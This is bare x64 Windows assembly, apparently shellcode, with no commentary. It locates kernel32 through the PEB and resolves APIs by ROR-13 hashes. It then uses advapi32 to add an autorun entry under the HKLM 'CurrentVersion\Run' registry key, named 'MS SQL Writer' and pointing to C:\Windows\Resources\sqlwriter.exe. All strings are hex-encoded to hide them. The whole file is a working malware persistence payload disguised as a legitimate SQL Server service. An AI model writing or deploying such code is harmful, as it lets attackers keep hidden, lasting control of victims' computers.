start:
    cld
    push rbp
    push rbx
    push rdi
    push rsi
    push r12
    push r13
    push r14
    push r15
    mov rbp, rsp
    sub rsp, 2048
    and rsp, 0xFFFFFFFFFFFFFFF0

resolve_kernel32:
    mov rcx, 0x60
    mov r8, qword ptr gs:[rcx]
    mov rdi, [r8 + 0x18]
    mov rdi, [rdi + 0x30]

search_kernel32:
    mov rbx, [rdi + 0x10]
    mov rsi, [rdi + 0x40]
    mov rdi, [rdi]
    cmp byte ptr [rsi + 24], 0
    jne search_kernel32
    mov dl, 0x4b
    cmp byte ptr [rsi], dl
    jne search_kernel32
    mov r12, rbx

    mov rcx, r12
    mov r8d, 0xec0e4e8e
    call lookup_api
    mov [rbp - 8], rax

load_advapi32:
    mov rax, 0x3233697061766461
    mov [rbp - 256], rax
    mov eax, 0x6c6c642e
    mov [rbp - 248], eax
    mov byte ptr [rbp - 244], 0

    lea rcx, [rbp - 256]
    sub rsp, 32
    call [rbp - 8]
    add rsp, 32

    test rax, rax
    jz done
    mov r13, rax

    mov rcx, r13
    mov r8d, 0xa84aeb81
    call lookup_api
    mov [rbp - 16], rax

    mov rcx, r13
    mov r8d, 0x2d1c9add
    call lookup_api
    mov [rbp - 24], rax

    mov rcx, r13
    mov r8d, 0x35e273e6
    call lookup_api
    mov [rbp - 32], rax

open_run_key:
    mov rax, 0x4552415754464f53
    mov [rbp - 256], rax
    mov rax, 0x6f736f7263694d5c
    mov [rbp - 248], rax
    mov rax, 0x6f646e69575c7466
    mov [rbp - 240], rax
    mov rax, 0x65727275435c7377
    mov [rbp - 232], rax
    mov rax, 0x6f6973726556746e
    mov [rbp - 224], rax
    mov eax, 0x75525c6e
    mov [rbp - 216], eax
    mov word ptr [rbp - 212], 0x006e

    mov ecx, 0x80000002
    lea rdx, [rbp - 256]
    xor r8, r8
    mov r9d, 0x0002
    sub rsp, 48
    lea rax, [rbp - 40]
    mov [rsp + 32], rax
    call [rbp - 16]
    add rsp, 48

    test eax, eax
    jnz done

set_run_value:
    mov rax, 0x57204c515320534d
    mov [rbp - 320], rax
    mov eax, 0x65746972
    mov [rbp - 312], eax
    mov word ptr [rbp - 308], 0x0072

    mov rax, 0x6f646e69575c3a43
    mov [rbp - 512], rax
    mov rax, 0x756f7365525c7377
    mov [rbp - 504], rax
    mov rax, 0x6c71735c73656372
    mov [rbp - 496], rax
    mov rax, 0x652e726574697277
    mov [rbp - 488], rax
    mov word ptr [rbp - 480], 0x6578
    mov byte ptr [rbp - 478], 0

    mov rcx, [rbp - 40]
    lea rdx, [rbp - 320]
    xor r8, r8
    mov r9d, 1
    sub rsp, 48
    lea rax, [rbp - 512]
    mov [rsp + 32], rax
    mov dword ptr [rsp + 40], 35
    call [rbp - 24]
    add rsp, 48

close_key:
    mov rcx, [rbp - 40]
    sub rsp, 32
    call [rbp - 32]
    add rsp, 32

done:
    mov rsp, rbp
    pop r15
    pop r14
    pop r13
    pop r12
    pop rsi
    pop rdi
    pop rbx
    pop rbp
    ret

lookup_api:
    push rbx
    push rdi
    push rsi
    push r12

    mov rbx, rcx
    mov eax, [rbx + 0x3C]
    mov edi, [rbx + rax + 0x88]
    add rdi, rbx

    mov ecx, [rdi + 0x18]
    mov eax, [rdi + 0x20]
    add rax, rbx
    mov r12, rax

lookup_loop:
    jecxz lookup_fail
    dec ecx

    mov esi, [r12 + rcx * 4]
    add rsi, rbx

    xor eax, eax
    xor edx, edx
calc_hash:
    lodsb
    test al, al
    jz check_hash
    ror edx, 13
    add edx, eax
    jmp calc_hash

check_hash:
    cmp edx, r8d
    jne lookup_loop

    mov eax, [rdi + 0x24]
    add rax, rbx
    movzx ecx, word ptr [rax + rcx * 2]

    mov eax, [rdi + 0x1C]
    add rax, rbx
    mov eax, [rax + rcx * 4]
    add rax, rbx

    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret

lookup_fail:
    xor rax, rax
    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret
